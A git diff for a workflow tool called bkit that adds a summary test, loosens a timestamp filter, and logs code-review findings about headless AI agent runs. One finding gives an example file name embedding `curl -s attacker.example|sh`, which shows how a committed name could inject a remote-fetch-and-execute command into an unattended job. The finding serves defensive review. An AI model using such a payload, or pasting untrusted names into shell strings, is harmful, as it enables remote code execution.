diff --git a/.bkit/core/engine/commands/workflow/workflows.test.ts b/.bkit/core/engine/commands/workflow/workflows.test.ts
index 6bee71a41..64b987e1e 100644
--- a/.bkit/core/engine/commands/workflow/workflows.test.ts
+++ b/.bkit/core/engine/commands/workflow/workflows.test.ts
@@ -5504,6 +5504,35 @@ describe("bkit workflows summary", () => {
     expect(section).toContain("debug.fix");
   });
 
+  it("ship rolls up choice rows written after a resumed ship run started", async () => {
+    const cwd = tree([]);
+    write(
+      cwd,
+      `${SREL}/status.jsonl`,
+      jsonl([
+        { type: "workflow-started", workflow: "ship", at: "2020-01-04T00:00:00Z" },
+        { type: "workflow-started", workflow: "debug", at: "2020-01-05T00:00:00Z" },
+        {
+          type: "decision-answer",
+          workflow: "debug",
+          at: "2020-01-05T00:01:00Z",
+          point: "debug.fix",
+          question: "the debug.fix question",
+          chose: "the debug.fix choice",
+          reason: "the recommendation",
+          why: "ask:false",
+          runtime: "LOCAL",
+          assumed: false,
+        },
+      ]),
+    );
+    const r = await summarize(cwd, "ship");
+    expect(r.code).toBe(0);
+    const md = fs.readFileSync(path.join(cwd, SREL, "ship-summary.md"), "utf-8");
+    const section = md.split("## Decisions Taken Without You\n")[1]!.split("\n## ")[0]!;
+    expect(section).toContain("debug.fix");
+  });
+
   it("refuses a status file with no run of the workflow, and a missing one", async () => {
     const cwd = tree([]);
     expect((await summarize(cwd, "ship")).code).toBe(16);
diff --git a/.bkit/core/engine/commands/workflow/workflows.ts b/.bkit/core/engine/commands/workflow/workflows.ts
index 7f44f34ae..c1cd25433 100644
--- a/.bkit/core/engine/commands/workflow/workflows.ts
+++ b/.bkit/core/engine/commands/workflow/workflows.ts
@@ -2268,8 +2268,7 @@ function summaryVerb(ctx: RunContext): number {
                 e.type === "decision-answer" &&
                 typeof e.point === "string" &&
                 ["design", "build", "debug"].includes(String(e.workflow)) &&
-                typeof e.at === "string" &&
-                e.at < started.at,
+                typeof e.at === "string",
             )
             .sort((a, b) => Date.parse(String(a.at)) - Date.parse(String(b.at)))
         : undefined,
diff --git a/dist/commands/workflow/workflows.js b/dist/commands/workflow/workflows.js
index e910272b8..8d61ee52d 100644
--- a/dist/commands/workflow/workflows.js
+++ b/dist/commands/workflow/workflows.js
@@ -1850,8 +1850,7 @@ function summaryVerb(ctx) {
                 .filter((e) => e.type === "decision-answer" &&
                 typeof e.point === "string" &&
                 ["design", "build", "debug"].includes(String(e.workflow)) &&
-                typeof e.at === "string" &&
-                e.at < started.at)
+                typeof e.at === "string")
                 .sort((a, b) => Date.parse(String(a.at)) - Date.parse(String(b.at)))
             : undefined,
         workstreams: organised === undefined ? undefined : parseWorkstreams(organised),
diff --git a/docs/deferrals.jsonl b/docs/deferrals.jsonl
index 4d9b97469..d7c73f60f 100644
--- a/docs/deferrals.jsonl
+++ b/docs/deferrals.jsonl
@@ -554,3 +554,6 @@
 {"schema":3,"ts":1796299698520,"firstTs":1796299698520,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-workflows-bkit-design-md-322","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"A headless design agent that writes `design-grill-{RUN}.md` once, after it decides `DRAFT_REVIEW`, runs the grill record first against a missing file, and the record's exit 2 stops the unattended design","description":"LOW build challenge finding at .bkit/core/workflows/bkit-design.md:322: A headless design agent that writes `design-grill-{RUN}.md` once, after it decides `DRAFT_REVIEW`, runs the grill record first against a missing file, and the record's exit 2 stops the unattended design. Done when: the `decisions record --from-grill` fence comes after the last instruction that writes `design-grill-{RUN}.md` (`bkit-design.md:325-329`: `DRAFT_REVIEW` and the first line under Draft Acceptance Scenario) and still runs only when nobody was asked. `readText` at `decisions.ts:75` exits 2 when the grill file is missing.","source":".bkit/core/workflows/bkit-design.md:322","status":"OPEN"}
 {"schema":3,"ts":1796299698521,"firstTs":1796299698521,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-engine-commands-workflow-workflows-ts-2272","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"A feature designed twice (first headless, then with the owner) still shows the owner, at ship, the first run's `the design assumes … Needs your confirmation` lines, though the newer design settled or dropped them","description":"LOW build challenge finding at .bkit/core/engine/commands/workflow/workflows.ts:2272: A feature designed twice (first headless, then with the owner) still shows the owner, at ship, the first run's `the design assumes … Needs your confirmation` lines, though the newer design settled or dropped them. Done when: the owner decides whether a newer design run supersedes an older run's grill assumptions in ship's roll-up. No agent can settle it: `.bkit/core/.bkit/workflows.md:1048` and the plan say ship lists the rows of every earlier design run. Design rows get no state check at ship (`stateAtShip` covers `build.*` only), and `featureRows` keeps every design row with `e.at < started.at`. If the owner picks supersede, `featureRows` keeps design rows only from the newest design run's `workflow-started` onward.","source":".bkit/core/engine/commands/workflow/workflows.ts:2272","status":"OPEN"}
 {"schema":3,"ts":1796299698522,"firstTs":1796299698522,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-workflows-bkit-debug-md-158","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"A test round scope holding shell syntax (a `\"`, `$(...)` or backtick in a `bkit:gate:*` script name or a status row's `scope`) reaches the shell when a headless debug run records its Loop Question choice, because the agent pastes engine prose into `--reason=\"{LOOP_TREND_LINE}\"`","description":"LOW build challenge finding at .bkit/core/workflows/bkit-debug.md:158: A test round scope holding shell syntax (a `\"`, `$(...)` or backtick in a `bkit:gate:*` script name or a status row's `scope`) reaches the shell when a headless debug run records its Loop Question choice, because the agent pastes engine prose into `--reason=\"{LOOP_TREND_LINE}\"`. Done when: The Loop Question record line passes `decisions record` no engine prose inside a double-quoted shell argument: its reason is built only from fixed-charset values (`{LOOP_TREND}`, `{LOOP_COUNTS}`, as the plan's sub-step 3 line specifies), or it reaches the engine without passing through the shell, and the `.claude`, `.cursor`, `.opencode` and `.codex` mirrors match the source.","source":".bkit/core/workflows/bkit-debug.md:158","status":"OPEN"}
+{"schema":3,"ts":1796304176380,"firstTs":1796304176380,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-engine-commands-workflow-summary-ts-515","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"Two ask-off Loop Question choices from different debug runs show as one line at ship: diagnose files are numbered by the run's own test round (`debug-failure-diagnose-{NORMAL_ATTEMPT}.md`, `bkit-debug.md:96,610`), so debug run 1 and debug run 2 both record `debug.fix` / `Q1 — Fix` / `B) Try again` with artifact `debug-failure-diagnose-2.md`; the `choiceRowsOf` key `[workflow, point, artifact ?? file, q, question, chose]` matches and the second run's choice is dropped (an empty `LOOP_ARTIFACT` collapses the same way)","description":"LOW build challenge finding at .bkit/core/engine/commands/workflow/summary.ts:515: Two ask-off Loop Question choices from different debug runs show as one line at ship: diagnose files are numbered by the run's own test round (`debug-failure-diagnose-{NORMAL_ATTEMPT}.md`, `bkit-debug.md:96,610`), so debug run 1 and debug run 2 both record `debug.fix` / `Q1 — Fix` / `B) Try again` with artifact `debug-failure-diagnose-2.md`; the `choiceRowsOf` key `[workflow, point, artifact ?? file, q, question, chose]` matches and the second run's choice is dropped (an empty `LOOP_ARTIFACT` collapses the same way). Done when: Choice rows that belong to different runs of the feature never share a dedupe key (the key tells the run apart, not the row's `at`), so each debug run's recorded choice gets its own line at ship, while a `--fix-task` copy within one run (`decisions.ts:966-971`, fresh `at`, same run) still lists once; `.bkit/core/.bkit/workflows.md:1048` names the new key.","source":".bkit/core/engine/commands/workflow/summary.ts:515","status":"OPEN"}
+{"schema":3,"ts":1796304176381,"firstTs":1796304176381,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-workflows-bkit-design-md-342","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"After an owner-stopped grill (answers under `Assumed, not confirmed` though the owner was asked), the unconditional Gate 3 line `Assumed answers recorded (decisions record)` tells the agent to run the record anyway; `decisions record --from-grill` checks nothing about who was asked and stamps every row `why: ask:false` (`decisions.ts:690`), so the design and ship summaries list stopped-interview answers as taken because `ask` was off, the case Open Question Q3 and plan line 121 keep out","description":"LOW build challenge finding at .bkit/core/workflows/bkit-design.md:342: After an owner-stopped grill (answers under `Assumed, not confirmed` though the owner was asked), the unconditional Gate 3 line `Assumed answers recorded (decisions record)` tells the agent to run the record anyway; `decisions record --from-grill` checks nothing about who was asked and stamps every row `why: ask:false` (`decisions.ts:690`), so the design and ship summaries list stopped-interview answers as taken because `ask` was off, the case Open Question Q3 and plan line 121 keep out. Done when: The Gate 3 line carries the step 5 condition (recorded only when nobody was asked, `decisions record --from-grill`), as plan line 558 (`Assumed answers recorded when nobody was asked (decisions record --from-grill)`) and test row 162 scope it, so a gate review after an owner-stopped grill neither records rows nor reads the gate as unmet.","source":".bkit/core/workflows/bkit-design.md:342","status":"OPEN"}
+{"schema":3,"ts":1796304176382,"firstTs":1796304176382,"updates":1,"kind":"deferral","key":"902-show-every-choice-challenge-low-bkit-core-workflows-bkit-debug-md-157","repo":"cbartens/bkit","bkit":{"version":"6.2.0"},"by":{"workflow":"build","step":"build-challenge"},"references":["902-show-every-choice"],"type":"issue","category":"correctness","severity":"LOW","reason":"low-severity","summary":"A file committed to the feature's log folder as `debug-failure-diagnose-1$(curl -s attacker.example|sh).md` runs its command inside an unattended debug job, because the agent pastes the newest diagnose file name into `--artifact=\"{LOOP_ARTIFACT}\"`","description":"LOW build challenge finding at .bkit/core/workflows/bkit-debug.md:157: A file committed to the feature's log folder as `debug-failure-diagnose-1$(curl -s attacker.example|sh).md` runs its command inside an unattended debug job, because the agent pastes the newest diagnose file name into `--artifact=\"{LOOP_ARTIFACT}\"`. Done when: The Loop Question record block (`bkit-debug.md:153-159`) puts no file name the agent found by listing a folder inside a shell string. `bkit-debug.md:146` holds the newest match of the open globs `debug-failure-diagnose-*.md` / `debug-failure-soak-*-log.md` as `LOOP_ARTIFACT`. The glob matches any committed name with that prefix and suffix, not only the engine-built `debug-failure-diagnose-{NORMAL_ATTEMPT}.md` (`bkit-debug.md:610`). Lines 157-158 paste that name into `[ -n \"{LOOP_ARTIFACT}\" ]` and `--artifact=\"{LOOP_ARTIFACT}\"`, where bash expands `$(...)`, backticks and `\"` before `relArtifact` (`decisions.ts:675-683`) sees the value. Fixed when one of these is true: `decisions record` takes the debug artifact from the run's own status rows (the newest `debug-failure-diagnose` or `debug-failure-soak` step row's `artifact`, a path the engine built from a number), or the block passes only a fixed-charset value such as the attempt number. In both cases a name holding shell syntax is never expanded, which matches `docs/security.md` § Input validation (pass variable arguments as argv) and § CI Auto-Route Trust (collaborator-controlled values that reach a shell or a path are allowlisted against shell metacharacters). `.bkit/core/.bkit/workflows.md` and the `.claude`, `.cursor`, `.opencode`, `.codex` and `.agents` mirrors match the source, and `dist/` is rebuilt if the engine changes. This is a separate argument from the deferred `--reason=\"{LOOP_TREND_LINE}\"` finding at `bkit-debug.md:158`, whose done-when covers engine prose only.","source":".bkit/core/workflows/bkit-debug.md:157","status":"OPEN"}
